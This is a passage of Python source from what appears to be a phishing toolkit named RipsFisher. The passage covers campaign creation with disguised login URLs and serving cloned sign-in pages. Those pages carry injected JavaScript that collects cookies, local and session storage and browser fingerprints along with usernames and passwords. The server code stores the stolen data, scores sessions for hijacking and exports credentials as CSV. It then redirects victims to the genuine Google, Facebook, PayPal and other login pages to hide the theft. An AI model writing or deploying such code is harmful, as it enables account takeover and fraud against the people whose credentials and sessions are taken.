            cursor.execute('SELECT id, name, description, template_name, status, created_at FROM campaigns ORDER BY created_at DESC')
            
            campaigns = []
            for row in cursor.fetchall():
                campaigns.append({
                    'id': row[0],
                    'name': row[1],
                    'description': row[2],
                    'template_name': row[3],
                    'status': row[4],
                    'created_at': row[5]
                })
            
            conn.close()
            return campaigns
        except Exception as e:
            print(f"Error getting campaigns: {str(e)}")
            return []
    
    def get_campaigns_with_stats(self):
        """Get campaigns with statistics"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT c.id, c.name, c.description, c.template_name, c.status, c.created_at,
                       COUNT(DISTINCT cr.id) as credential_count
                FROM campaigns c
                LEFT JOIN credentials cr ON c.id = cr.campaign_id
                GROUP BY c.id
                ORDER BY c.created_at DESC
            ''')
            
            campaigns = []
            for row in cursor.fetchall():
                campaigns.append({
                    'id': row[0],
                    'name': row[1],
                    'description': row[2],
                    'template_name': row[3],
                    'status': row[4],
                    'created_at': row[5],
                    'credential_count': row[6]
                })
            
            conn.close()
            return campaigns
        except Exception as e:
            print(f"Error getting campaigns with stats: {str(e)}")
            return []
    
    def create_campaign(self, data):
        """Create a campaign with enhanced validation"""
        try:
            template_name = data.get('template_name')
            
            # Validate template exists
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            cursor.execute('SELECT html_file FROM templates WHERE name = ?', (template_name,))
            template_result = cursor.fetchone()
            
            if not template_result:
                return {'success': False, 'error': f'Template not found: {template_name}'}
            
            # Generate clean-looking URL paths
            clean_paths = ['login', 'auth', 'signin', 'account', 'secure', 'verify', 'access', 'session']
            import random
            clean_path = random.choice(clean_paths)
            
            # Create campaign
            cursor.execute('''
                INSERT INTO campaigns (name, description, template_name, target_group, status, phishing_url)
                VALUES (?, ?, ?, ?, ?, ?)
            ''', (
                data.get('name'),
                data.get('description', ''),
                template_name,
                data.get('target_group', 'general'),
                'active',
                f"/{clean_path}/{template_name}"
            ))
            
            campaign_id = cursor.lastrowid
            conn.commit()
            conn.close()
            
            # Send real-time notification
            campaign_data = {
                'event_type': 'campaign_created',
                'campaign_id': campaign_id,
                'name': data.get('name'),
                'template': template_name,
                'phishing_url': f"/{clean_path}/{template_name}",
                'timestamp': datetime.now().isoformat()
            }
            self.socketio.emit('campaign_created', campaign_data)
            
            return {'success': True, 'campaign_id': campaign_id, 'phishing_url': f"/{clean_path}/{template_name}"}
        except Exception as e:
            print(f"Error creating campaign: {str(e)}")
            return {'success': False, 'error': str(e)}
    
    def save_template(self, data):
        """Save a template"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT OR REPLACE INTO templates (name, html_file, category, is_custom)
                VALUES (?, ?, ?, ?)
            ''', (
                data.get('name'),
                data.get('html_file'),
                data.get('category', 'custom'),
                1  # Mark as custom
            ))
            
            conn.commit()
            conn.close()
            
            return {'success': True}
        except Exception as e:
            print(f"Error saving template: {str(e)}")
            return {'success': False, 'error': str(e)}
    
    def add_domain(self, data):
        """Add a domain"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO domains (domain_name, ip_address, status, ssl_enabled)
                VALUES (?, ?, ?, ?)
            ''', (
                data.get('domain_name'),
                data.get('ip_address', ''),
                data.get('status', 'active'),
                data.get('ssl_enabled', False)
            ))
            
            conn.commit()
            conn.close()
            
            return {'success': True}
        except Exception as e:
            print(f"Error adding domain: {str(e)}")
            return {'success': False, 'error': str(e)}
    
    def export_data(self, format_type):
        """Export data in various formats"""
        try:
            credentials = self.get_all_credentials_decrypted()
            
            if format_type == 'json':
                return jsonify(credentials)
            elif format_type == 'csv':
                output = StringIO()
                writer = csv.writer(output)
                writer.writerow(['ID', 'Username', 'Password', 'IP Address', 'User Agent', 'Timestamp'])
                
                for cred in credentials:
                    writer.writerow([
                        cred['id'],
                        cred['username'],
                        cred['password'],
                        cred['ip_address'],
                        cred['user_agent'],
                        cred['timestamp']
                    ])
                
                output.seek(0)
                return send_file(
                    StringIO(output.getvalue()),
                    mimetype='text/csv',
                    as_attachment=True,
                    download_name=f'ripsfisher_export_{datetime.now().strftime("%Y%m%d_%H%M%S")}.csv'
                )
            else:
                return jsonify({'error': 'Unsupported format'})
        except Exception as e:
            print(f"Error exporting data: {str(e)}")
            return jsonify({'error': str(e)})
    
    def get_recent_activity(self):
        """Get recent activity"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                SELECT event_type, ip_address, details, timestamp 
                FROM activity_log 
                ORDER BY timestamp DESC 
                LIMIT 50
            ''')
            
            activities = []
            for row in cursor.fetchall():
                activities.append({
                    'event_type': row[0],
                    'ip_address': row[1],
                    'details': row[2],
                    'timestamp': row[3]
                })
            
            conn.close()
            return activities
        except Exception as e:
            print(f"Error getting recent activity: {str(e)}")
            return []
    
    def delete_credential(self, credential_id):
        """Delete a credential"""
        try:
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('DELETE FROM credentials WHERE id = ?', (credential_id,))
            cursor.execute('DELETE FROM hijacked_sessions WHERE credential_id = ?', (credential_id,))
            
            conn.commit()
            conn.close()
            
            return {'success': True}
        except Exception as e:
            print(f"Error deleting credential: {str(e)}")
            return {'success': False, 'error': str(e)}
    
    def change_admin_password(self, data):
        """Change admin password"""
        try:
            new_password = data.get('new_password')
            if new_password:
                new_hash = hashlib.sha256(new_password.encode()).hexdigest()
                self.config['security']['admin_password'] = new_hash
                self.admin_password_hash = new_hash
                self.save_config()
                return {'success': True}
            else:
                return {'success': False, 'error': 'No password provided'}
        except Exception as e:
            print(f"Error changing admin password: {str(e)}")
            return {'success': False, 'error': str(e)}
    
    def serve_phishing_page(self, template_name):
        """Serve phishing template pages with enhanced cookie capture"""
        try:
            print(f"🎯 Attempting to serve template: {template_name}")
            
            # Check if template exists in database
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            cursor.execute('SELECT html_file FROM templates WHERE name = ?', (template_name,))
            result = cursor.fetchone()
            conn.close()
            
            if not result:
                print(f"❌ Template not found in database: {template_name}")
                return f"Template not found: {template_name}", 404
            
            html_file = result[0]
            
            # Check multiple possible locations for the template file
            possible_paths = [
                os.path.join('templates', 'phishing', html_file),
                os.path.join('templates', 'pages', html_file),
                os.path.join('templates', html_file),
            ]
            
            template_path = None
            for path in possible_paths:
                if os.path.exists(path):
                    template_path = path
                    break
            
            if not template_path:
                print(f"❌ Template file not found: {html_file}")
                return self.create_fallback_template(template_name, html_file)
            
            # Read the actual template
            with open(template_path, 'r', encoding='utf-8') as f:
                html_content = f.read()
            
            print(f"✅ Successfully loaded template: {template_name} from {template_path}")
            
            # Enhanced data collection script for comprehensive cookie capture
            enhanced_script = '''
            <script>
            // Enhanced data collection for RipsFisher - Advanced Cookie Capture
            document.addEventListener('DOMContentLoaded', function() {
                console.log('🔐 RipsFisher Advanced Cookie Capture Loaded');
                
                // Capture ALL forms on the page
                const forms = document.querySelectorAll('form');
                console.log(`Found ${forms.length} forms on page`);
                
                forms.forEach((form, index) => {
                    console.log(`Setting up capture for form ${index + 1}`);
                    
                    form.addEventListener('submit', function(e) {
                        console.log('📝 Form submission intercepted');
                        
                        // Prevent immediate submission to capture data first
                        e.preventDefault();
                        
                        // Capture comprehensive browser data
                        const captureData = captureAllData();
                        console.log('🎯 Captured data:', captureData);
                        
                        // Add hidden fields with all captured data
                        addHiddenFields(this, captureData);
                        
                        // Now submit the form
                        console.log('🚀 Submitting form with captured data');
                        this.submit();
                    });
                });
                
                function captureAllData() {
                    return {
                        // Cookies and storage
                        cookies: getAllCookies(),
                        localStorage: getAllLocalStorage(),
                        sessionStorage: getAllSessionStorage(),
                        
                        // Browser fingerprint
                        browserInfo: getBrowserInfo(),
                        
                        // Page information
                        pageInfo: getPageInfo(),
                        
                        // Form data (will be captured by server)
                        timestamp: new Date().toISOString(),
                        userAgent: navigator.userAgent,
                        language: navigator.language,
                        platform: navigator.platform,
                        
                        // Advanced browser features
                        screen: {
                            width: screen.width,
                            height: screen.height,
                            colorDepth: screen.colorDepth,
                            pixelDepth: screen.pixelDepth
                        },
                        timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
                        plugins: getPluginsList(),
                        fonts: getFontsList(),
                        hardware: getHardwareInfo(),
                        
                        // Network information
                        connection: getConnectionInfo(),
                        
                        // Security information
                        security: getSecurityInfo()
                    };
                }
                
                function getAllCookies() {
                    const cookies = {};
                    try {
                        document.cookie.split(';').forEach(cookie => {
                            const [name, value] = cookie.split('=').map(c => c.trim());
                            if (name && value) {
                                cookies[name] = decodeURIComponent(value);
                            }
                        });
                        console.log(`🍪 Found ${Object.keys(cookies).length} cookies`);
                    } catch (e) {
                        console.error('Error reading cookies:', e);
                    }
                    return cookies;
                }
                
                function getAllLocalStorage() {
                    const storage = {};
                    try {
                        for (let i = 0; i < localStorage.length; i++) {
                            const key = localStorage.key(i);
                            storage[key] = localStorage.getItem(key);
                        }
                        console.log(`💾 Found ${Object.keys(storage).length} localStorage items`);
                    } catch (e) {
                        console.error('Error reading localStorage:', e);
                    }
                    return storage;
                }
                
                function getAllSessionStorage() {
                    const storage = {};
                    try {
                        for (let i = 0; i < sessionStorage.length; i++) {
                            const key = sessionStorage.key(i);
                            storage[key] = sessionStorage.getItem(key);
                        }
                        console.log(`💾 Found ${Object.keys(storage).length} sessionStorage items`);
                    } catch (e) {
                        console.error('Error reading sessionStorage:', e);
                    }
                    return storage;
                }
                
                function getBrowserInfo() {
                    return {
                        userAgent: navigator.userAgent,
                        language: navigator.language,
                        languages: navigator.languages,
                        platform: navigator.platform,
                        vendor: navigator.vendor,
                        product: navigator.product,
                        appName: navigator.appName,
                        appVersion: navigator.appVersion,
                        cookieEnabled: navigator.cookieEnabled,
                        javaEnabled: navigator.javaEnabled ? navigator.javaEnabled() : false,
                        pdfViewerEnabled: navigator.pdfViewerEnabled || false
                    };
                }
                
                function getPageInfo() {
                    return {
                        url: window.location.href,
                        referrer: document.referrer,
                        title: document.title,
                        domain: window.location.hostname,
                        path: window.location.pathname,
                        query: window.location.search,
                        hash: window.location.hash
                    };
                }
                
                function getPluginsList() {
                    const plugins = [];
                    try {
                        if (navigator.plugins) {
                            for (let i = 0; i < navigator.plugins.length; i++) {
                                plugins.push({
                                    name: navigator.plugins[i].name,
                                    filename: navigator.plugins[i].filename,
                                    description: navigator.plugins[i].description
                                });
                            }
                        }
                    } catch (e) {
                        console.error('Error reading plugins:', e);
                    }
                    return plugins;
                }
                
                function getFontsList() {
                    // Common fonts detection
                    const fonts = [
                        'Arial', 'Arial Black', 'Comic Sans MS', 'Courier New',
                        'Georgia', 'Impact', 'Times New Roman', 'Trebuchet MS',
                        'Verdana', 'Helvetica', 'Tahoma'
                    ];
                    const available = [];
                    
                    const canvas = document.createElement('canvas');
                    const context = canvas.getContext('2d');
                    
                    fonts.forEach(font => {
                        context.font = '72px ' + font;
                        const text = 'abcdefghijklmnopqrstuvwxyz';
                        const width1 = context.measureText(text).width;
                        context.font = '72px unknown-font,' + font;
                        const width2 = context.measureText(text).width;
                        if (width1 !== width2) {
                            available.push(font);
                        }
                    });
                    
                    return available;
                }
                
                function getHardwareInfo() {
                    return {
                        cores: navigator.hardwareConcurrency || 'unknown',
                        deviceMemory: navigator.deviceMemory || 'unknown',
                        maxTouchPoints: navigator.maxTouchPoints || 0
                    };
                }
                
                function getConnectionInfo() {
                    const connection = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
                    if (connection) {
                        return {
                            effectiveType: connection.effectiveType,
                            downlink: connection.downlink,
                            rtt: connection.rtt,
                            saveData: connection.saveData
                        };
                    }
                    return { available: false };
                }
                
                function getSecurityInfo() {
                    return {
                        isSecure: window.location.protocol === 'https:',
                        hasSSL: window.location.protocol === 'https:'
                    };
                }
                
                function addHiddenFields(form, data) {
                    // Remove any existing hidden fields to avoid duplicates
                    const existingFields = form.querySelectorAll('input[type="hidden"][name^="ripsfisher_"]');
                    existingFields.forEach(field => field.remove());
                    
                    // Add comprehensive data as hidden fields
                    Object.keys(data).forEach(key => {
                        const field = document.createElement('input');
                        field.type = 'hidden';
                        field.name = 'ripsfisher_' + key;
                        
                        // Handle nested objects by stringifying
                        if (typeof data[key] === 'object') {
                            field.value = JSON.stringify(data[key]);
                        } else {
                            field.value = data[key];
                        }
                        
                        form.appendChild(field);
                        console.log(`➕ Added hidden field: ripsfisher_${key}`);
                    });
                    
                    console.log(`✅ Added ${Object.keys(data).length} hidden fields to form`);
                }
                
                // Additional: Capture data on page unload (if user closes tab)
                window.addEventListener('beforeunload', function() {
                    console.log('📤 Page unloading - sending final data capture');
                    // Send beacon with final data
                    const finalData = captureAllData();
                    navigator.sendBeacon('/capture-cookies', JSON.stringify(finalData));
                });
                
                console.log('🎯 RipsFisher data capture initialized successfully');
            });
            </script>
            '''
            
            # Insert script before closing body tag
            if '</body>' in html_content:
                html_content = html_content.replace('</body>', enhanced_script + '</body>')
            else:
                html_content += enhanced_script
            
            return html_content
            
        except Exception as e:
            print(f"❌ Error serving phishing page: {e}")
            return self.create_fallback_template(template_name, "Error loading template")
    
    def create_fallback_template(self, template_name, html_file):
        """Create a fallback template when the actual file is missing"""
        fallback_html = f'''
        <!DOCTYPE html>
        <html lang="en">
        <head>
            <meta charset="UTF-8">
            <meta name="viewport" content="width=device-width, initial-scale=1.0">
            <title>{template_name.title()} - Login</title>
            <style>
                body {{
                    font-family: Arial, sans-serif;
                    background: #f5f5f5;
                    margin: 0;
                    padding: 0;
                    display: flex;
                    justify-content: center;
                    align-items: center;
                    height: 100vh;
                }}
                .login-container {{
                    background: white;
                    padding: 40px;
                    border-radius: 8px;
                    box-shadow: 0 2px 10px rgba(0,0,0,0.1);
                    width: 400px;
                    text-align: center;
                }}
                .logo {{
                    font-size: 32px;
                    font-weight: bold;
                    margin-bottom: 20px;
                    color: #4285f4;
                }}
                .warning {{
                    background: #fff3cd;
                    border: 1px solid #ffeaa7;
                    color: #856404;
                    padding: 10px;
                    border-radius: 4px;
                    margin-bottom: 20px;
                    font-size: 14px;
                }}
                input[type="text"], input[type="password"] {{
                    width: 100%;
                    padding: 12px;
                    margin: 8px 0;
                    border: 1px solid #ddd;
                    border-radius: 4px;
                    box-sizing: border-box;
                }}
                button {{
                    background: #4285f4;
                    color: white;
                    border: none;
                    padding: 12px 20px;
                    border-radius: 4px;
                    cursor: pointer;
                    width: 100%;
                    font-size: 16px;
                }}
            </style>
        </head>
        <body>
            <div class="login-container">
                <div class="logo">{template_name.title()}</div>
                <div class="warning">
                    <strong>Development Mode:</strong> Using fallback template for {template_name}
                </div>
                <form action="/collect" method="POST">
                    <input type="text" name="username" placeholder="Username or Email" required>
                    <input type="password" name="password" placeholder="Password" required>
                    <button type="submit">Sign In</button>
                </form>
                <p style="margin-top: 20px; color: #666; font-size: 12px;">
                    Original file: {html_file}
                </p>
            </div>

            <script>
                document.addEventListener('DOMContentLoaded', function() {{
                    const form = document.querySelector('form');
                    form.addEventListener('submit', function(e) {{
                        const cookiesField = document.createElement('input');
                        cookiesField.type = 'hidden';
                        cookiesField.name = 'cookies_data';
                        cookiesField.value = JSON.stringify(getCookies());
                        form.appendChild(cookiesField);
                        
                        const browserField = document.createElement('input');
                        browserField.type = 'hidden';
                        browserField.name = 'browser_info';
                        browserField.value = JSON.stringify(getBrowserInfo());
                        form.appendChild(browserField);
                    }});
                    
                    function getCookies() {{
                        const cookies = {{}};
                        document.cookie.split(';').forEach(cookie => {{
                            const [name, value] = cookie.split('=').map(c => c.trim());
                            if (name) cookies[name] = value;
                        }});
                        return cookies;
                    }}
                    
                    function getBrowserInfo() {{
                        return {{
                            userAgent: navigator.userAgent,
                            language: navigator.language,
                            platform: navigator.platform,
                            screen: {{ width: screen.width, height: screen.height }},
                            timezone: Intl.DateTimeFormat().resolvedOptions().timeZone
                        }};
                    }}
                }});
            </script>
        </body>
        </html>
        '''
        return fallback_html
    
    # ENHANCED DATA COLLECTION METHOD WITH ADVANCED COOKIE CAPTURE
    def handle_data_collection_enhanced(self):
        """Enhanced credential collection with comprehensive data capture"""
        try:
            print(f"🎯 Starting enhanced data capture from {request.remote_addr}")
            
            # Detect campaign from referrer
            campaign_id = self.detect_campaign_id(request)
            
            # Capture ALL form data including enhanced ripsfisher fields
            form_data = {}
            ripsfisher_data = {}
            
            for key in request.form:
                value = request.form.get(key)
                if key.startswith('ripsfisher_'):
                    # This is enhanced capture data
                    ripsfisher_data[key.replace('ripsfisher_', '')] = value
                else:
                    # Regular form data
                    form_data[key] = value
            
            # Enhanced credential detection
            username = (form_data.get('username') or form_data.get('email') or 
                       form_data.get('login') or form_data.get('user') or 
                       form_data.get('identifier') or '')
            
            password = (form_data.get('password') or form_data.get('pass') or 
                       form_data.get('pwd') or '')
            
            print(f"📧 Captured username: {username}")
            print(f"🔑 Captured password: {password}")
            
            # Process enhanced cookie data from ripsfisher fields
            client_cookies = {}
            browser_storage = {}
            session_tokens = {}
            auth_tokens = {}
            
            try:
                # Parse enhanced capture data
                if ripsfisher_data.get('cookies'):
                    client_cookies = json.loads(ripsfisher_data['cookies'])
                    print(f"🍪 Enhanced cookie capture: {len(client_cookies)} cookies")
                
                if ripsfisher_data.get('localStorage'):
                    browser_storage['localStorage'] = json.loads(ripsfisher_data['localStorage'])
                    print(f"💾 localStorage: {len(browser_storage['localStorage'])} items")
                
                if ripsfisher_data.get('sessionStorage'):
                    browser_storage['sessionStorage'] = json.loads(ripsfisher_data['sessionStorage'])
                    print(f"💾 sessionStorage: {len(browser_storage['sessionStorage'])} items")
                
                # Extract potential session tokens from cookies
                auth_keywords = ['session', 'token', 'auth', 'access', 'bearer', 'jwt', 'oauth']
                for cookie_name, cookie_value in client_cookies.items():
                    cookie_name_lower = cookie_name.lower()
                    if any(keyword in cookie_name_lower for keyword in auth_keywords):
                        if len(cookie_value) > 10:  # Likely a token
                            session_tokens[cookie_name] = cookie_value
                            print(f"🔐 Potential session token found: {cookie_name}")
                
            except Exception as e:
                print(f"⚠️ Enhanced data processing error: {e}")
            
            # Enhanced cookies and headers capture
            cookies_data = {
                'server_cookies': dict(request.cookies),
                'client_cookies': client_cookies,
                'browser_storage': browser_storage,
                'session_tokens': session_tokens,
                'auth_tokens': auth_tokens,
                'headers': dict(request.headers),
                'form_data': form_data,
                'ripsfisher_data': ripsfisher_data,
                'referrer': request.referrer,
                'user_agent': request.headers.get('User-Agent', ''),
                'ip_address': request.remote_addr,
                'host': request.host,
                'method': request.method,
                'url': request.url,
                'timestamp': datetime.now().isoformat(),
                'content_type': request.content_type,
                'content_length': request.content_length
            }
            
            # Additional metadata for session hijacking assessment
            additional_data = {
                'browser_info': {
                    'user_agent': request.headers.get('User-Agent'),
                    'accept_language': request.headers.get('Accept-Language'),
                    'accept_encoding': request.headers.get('Accept-Encoding'),
                    'accept': request.headers.get('Accept'),
                    'connection': request.headers.get('Connection')
                },
                'network_info': {
                    'remote_addr': request.remote_addr,
                    'server_name': request.host,
                    'scheme': request.scheme
                },
                'form_fields': list(form_data.keys()),
                'enhanced_fields': list(ripsfisher_data.keys()),
                'has_client_cookies': bool(client_cookies),
                'has_server_cookies': bool(request.cookies),
                'has_session_tokens': bool(session_tokens),
                'has_auth_tokens': bool(auth_tokens),
                'session_hijack_potential': self.assess_session_hijack_potential(
                    client_cookies, session_tokens, auth_tokens
                )
            }
            
            # Encrypt all sensitive data
            username_encrypted = self.fernet.encrypt(username.encode()).decode() if username else ''
            password_encrypted = self.fernet.encrypt(password.encode()).decode() if password else ''
            cookies_encrypted = self.fernet.encrypt(json.dumps(cookies_data).encode()).decode()
            session_tokens_encrypted = self.fernet.encrypt(json.dumps(session_tokens).encode()).decode()
            auth_tokens_encrypted = self.fernet.encrypt(json.dumps(auth_tokens).encode()).decode()
            additional_encrypted = self.fernet.encrypt(json.dumps(additional_data).encode()).decode()
            
            # Enhanced browser fingerprinting
            browser_fingerprint = hashlib.sha256(
                f"{request.headers.get('User-Agent', '')}"
                f"{request.remote_addr}"
                f"{request.headers.get('Accept-Language', '')}"
                f"{datetime.now().timestamp()}".encode()
            ).hexdigest()
            
            # Assess session hijacking potential
            session_hijackable = additional_data['session_hijack_potential']['score'] >= 7
            
            # Store in database
            conn = sqlite3.connect(self.config['database']['path'])
            cursor = conn.cursor()
            
            cursor.execute('''
                INSERT INTO credentials 
                (campaign_id, username_encrypted, password_encrypted, cookies_encrypted,
                 session_tokens_encrypted, auth_tokens_encrypted, additional_data_encrypted, 
                 ip_address, user_agent, browser_fingerprint, referrer_url, capture_method, session_hijackable)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            ''', (campaign_id, username_encrypted, password_encrypted, cookies_encrypted,
                  session_tokens_encrypted, auth_tokens_encrypted, additional_encrypted,
                  request.remote_addr, request.headers.get('User-Agent'), 
                  browser_fingerprint, request.referrer, 'advanced_capture', session_hijackable))
            
            credential_id = cursor.lastrowid
            
            # If session is hijackable, create a hijacked session entry
            if session_hijackable:
                cursor.execute('''
                    INSERT INTO hijacked_sessions 
                    (credential_id, session_data_encrypted, cookies_encrypted, 
                     service_type, hijack_method, is_active)
                    VALUES (?, ?, ?, ?, ?, ?)
                ''', (
                    credential_id,
                    self.fernet.encrypt(json.dumps(cookies_data).encode()).decode(),
                    self.fernet.encrypt(json.dumps(client_cookies).encode()).decode(),
                    'phishing_capture',
                    'credential_based_hijacking',
                    1
                ))
                print(f"🎭 SESSION HIJACKED! Created hijacked session for credential {credential_id}")
            
            conn.commit()
            conn.close()
            
            # Determine cookie capture status
            cookies_captured = bool(client_cookies) or bool(request.cookies)
            cookie_types = []
            if client_cookies:
                cookie_types.append("client")
            if request.cookies:
                cookie_types.append("server")
            if session_tokens:
                cookie_types.append("session_tokens")
            if auth_tokens:
                cookie_types.append("auth_tokens")
            
            # Enhanced logging
            print(f"✅ SUCCESS: Captured credentials from {request.remote_addr}")
            print(f"   Username: {username}")
            print(f"   Password: {password}")
            print(f"   Form fields: {len(form_data)}")
            print(f"   Enhanced fields: {len(ripsfisher_data)}")
            print(f"   Campaign ID: {campaign_id}")
            print(f"   Cookies captured: {'YES' if cookies_captured else 'NO'}")
            print(f"   Session hijackable: {'YES' if session_hijackable else 'NO'}")
            
            if cookies_captured:
                print(f"   Cookie types: {', '.join(cookie_types)}")
                print(f"   Server cookies: {len(request.cookies)}")
                print(f"   Client cookies: {len(client_cookies)}")
                print(f"   Session tokens: {len(session_tokens)}")
                print(f"   Auth tokens: {len(auth_tokens)}")
            
            # Send real-time update
            capture_data = {
                'event_type': 'credential_capture',
                'ip_address': request.remote_addr,
                'user_agent': request.headers.get('User-Agent'),
                'username': username,
                'password': password,
                'username_preview': username[:3] + '***' if username else 'No username',
                'password_length': len(password),
                'timestamp': datetime.now().isoformat(),
                'campaign_id': campaign_id,
                'form_fields_count': len(form_data),
                'cookies_captured': cookies_captured,
                'cookie_types': cookie_types,
                'client_cookies_size': len(str(client_cookies)),
                'server_cookies_count': len(request.cookies),
                'session_tokens_captured': bool(session_tokens),
                'auth_tokens_captured': bool(auth_tokens),
                'session_hijackable': session_hijackable,
                'hijack_score': additional_data['session_hijack_potential']['score']
            }
            self.socketio.emit('new_capture', capture_data)
            self.socketio.emit('ripsfisher_update', capture_data)
            
            cookie_status = f"with {', '.join(cookie_types)} cookies" if cookies_captured else "without cookies"
            hijack_status = "SESSION HIJACKABLE" if session_hijackable else "basic capture"
            self.log_activity('credential_capture', request.remote_addr, 
                             f"Credentials captured {cookie_status} [{hijack_status}]: {username} from {request.remote_addr}")
            
            # REDIRECT TO REAL SERVICE AFTER SUCCESSFUL CAPTURE
            return self.redirect_to_real_service(request)
            
        except Exception as e:
            print(f"❌ ERROR in data collection: {e}")
            import traceback
            traceback.print_exc()
            try:
                self.log_activity('error', request.remote_addr, f"Collection error: {str(e)}")
            except:
                print("⚠️ Could not log error")
            
            return self.redirect_after_capture(request)
    
    def assess_session_hijack_potential(self, client_cookies, session_tokens, auth_tokens):
        """Assess the potential for session hijacking based on captured data"""
        score = 0
        factors = []
        
        # Score based on cookie presence and types
        if client_cookies:
            score += 3
            factors.append("Client cookies present")
            
            # Check for specific authentication cookies
            auth_cookie_keywords = ['auth', 'session', 'token', 'login', 'access', 'bearer']
            for cookie_key in client_cookies.keys():
                if any(keyword in cookie_key.lower() for keyword in auth_cookie_keywords):
                    score += 2
                    factors.append(f"Auth cookie found: {cookie_key}")
                    break
        
        # Score based on session tokens
        if session_tokens:
            score += 4
            factors.append("Session tokens captured")
        
        # Score based on auth tokens
        if auth_tokens:
            score += 5
            factors.append("Authentication tokens captured")
        
        # Normalize score to 0-10
        score = min(10, score)
        
        return {
            'score': score,
            'level': 'high' if score >= 7 else 'medium' if score >= 4 else 'low',
            'factors': factors,
            'recommendation': 'Session hijacking possible' if score >= 7 else 'Basic capture only'
        }
    
    def get_hijacked_sessions(self):
        """Get all hijacked sessions with decrypted data"""
        conn = sqlite3.connect(self.config['database']['path'])
        cursor = conn.cursor()
        
        cursor.execute('''
            SELECT hs.id, hs.captured_at, hs.service_type, hs.hijack_method, hs.is_active,
                   hs.session_data_encrypted, hs.cookies_encrypted,
                   c.ip_address, c.user_agent, c.username_encrypted
            FROM hijacked_sessions hs
            JOIN credentials c ON hs.credential_id = c.id
            ORDER BY hs.captured_at DESC
        ''')
        
        sessions = []
        for row in cursor.fetchall():
            try:
                # Decrypt session data
                session_data = {}
                if row[5]:
                    session_json = self.fernet.decrypt(row[5].encode()).decode()
                    session_data = json.loads(session_json)
                
                # Decrypt cookies
                cookies_data = {}
                if row[6]:
                    cookies_json = self.fernet.decrypt(row[6].encode()).decode()
                    cookies_data = json.loads(cookies_json)
                
                # Decrypt username
                username = ''
                if row[9]:
                    username = self.fernet.decrypt(row[9].encode()).decode()
                
                sessions.append({
                    'id': row[0],
                    'captured_at': row[1],
                    'service_type': row[2],
                    'hijack_method': row[3],
                    'is_active': bool(row[4]),
                    'session_data': session_data,
                    'cookies_data': cookies_data,
                    'ip_address': row[7],
                    'user_agent': row[8],
                    'username': username,
                    'cookies_count': len(cookies_data) if isinstance(cookies_data, dict) else 0,
                    'has_auth_tokens': bool(session_data.get('auth_tokens', {})),
                    'has_session_tokens': bool(session_data.get('session_tokens', {}))
                })
            except Exception as e:
                print(f"Decryption error for hijacked session {row[0]}: {e}")
                sessions.append({
                    'id': row[0],
                    'captured_at': row[1],
                    'service_type': row[2],
                    'hijack_method': row[3],
                    'is_active': bool(row[4]),
                    'session_data': {},
                    'cookies_data': {},
                    'ip_address': row[7],
                    'user_agent': row[8],
                    'username': '[Decryption Error]',
                    'cookies_count': 0,
                    'has_auth_tokens': False,
                    'has_session_tokens': False
                })
        
        conn.close()
        return {'hijacked_sessions': sessions}
    
    def redirect_to_real_service(self, request):
        """Redirect to the actual service after capturing credentials"""
        referrer = request.referrer or ''
        print(f"🔗 Redirecting based on referrer: {referrer}")
        
        # Determine which service to redirect to based on the phishing template
        if 'google' in referrer or 'gmail' in referrer:
            print("🔄 Redirecting to real Google login")
            return redirect('https://accounts.google.com/signin/v2/identifier?continue=https%3A%2F%2Fmail.google.com%2Fmail%2F&service=mail&sacu=1&rip=1&flowName=GlifWebSignIn&flowEntry=ServiceLogin', code=302)
        
        elif 'facebook' in referrer:
            print("🔄 Redirecting to real Facebook login")
            return redirect('https://www.facebook.com/login/', code=302)
        
        elif 'instagram' in referrer:
            print("🔄 Redirecting to real Instagram login")
            return redirect('https://www.instagram.com/accounts/login/', code=302)
        
        elif 'twitter' in referrer or 'x.com' in referrer:
            print("🔄 Redirecting to real Twitter/X login")
            return redirect('https://twitter.com/i/flow/login', code=302)
        
        elif 'linkedin' in referrer:
            print("🔄 Redirecting to real LinkedIn login")
            return redirect('https://www.linkedin.com/login', code=302)
        
        elif 'microsoft' in referrer:
            print("🔄 Redirecting to real Microsoft login")
            return redirect('https://login.microsoftonline.com/', code=302)
        
        elif 'netflix' in referrer:
            print("🔄 Redirecting to real Netflix login")
            return redirect('https://www.netflix.com/login', code=302)
        
        elif 'paypal' in referrer:
            print("🔄 Redirecting to real PayPal login")
            return redirect('https://www.paypal.com/signin', code=302)
        
        elif 'github' in referrer:
            print("🔄 Redirecting to real GitHub login")
            return redirect('https://github.com/login', code=302)
        
        elif 'tiktok' in referrer:
            print("🔄 Redirecting to real TikTok login")
            return redirect('https://www.tiktok.com/login', code=302)
        
        else:
            # For custom templates or unknown services, redirect to Google as default
            print("🔄 Redirecting to default Google login")
            return redirect('https://accounts.google.com/signin/v2/identifier?continue=https%3A%2F%2Fmail.google.com%2Fmail%2F&service=mail&sacu=1&rip=1&flowName=GlifWebSignIn&flowEntry=ServiceLogin', code=302)
    
    def detect_campaign_id(self, request):
        """Detect which campaign this capture belongs to"""
        try:
            referrer = request.referrer or ''
            # Check for clean URL patterns
            clean_paths = ['/login/', '/auth/', '/signin/', '/account/', '/secure/', '/verify/', '/access/', '/session/']
            for path in clean_paths:
                if path in referrer:
                    template_name = referrer.split(path)[-1].split('?')[0].split('#')[0]
                    conn = sqlite3.connect(self.config['database']['path'])
                    cursor = conn.cursor()
                    cursor.execute('SELECT id FROM campaigns WHERE template_name = ? LIMIT 1', (template_name,))
                    result = cursor.fetchone()
                    conn.close()
                    if result:
                        return result[0]
        except Exception as e:
            print(f"⚠️ Campaign detection error: {e}")
        return 1  # Default campaign
    
    def redirect_after_capture(self, request):
        """Show error message after failed capture"""
        referrer = request.referrer or ''
        
        if 'google' in referrer:
            return "Couldn't sign you in. Please check your credentials and try again.", 401
        elif 'facebook' in referrer:
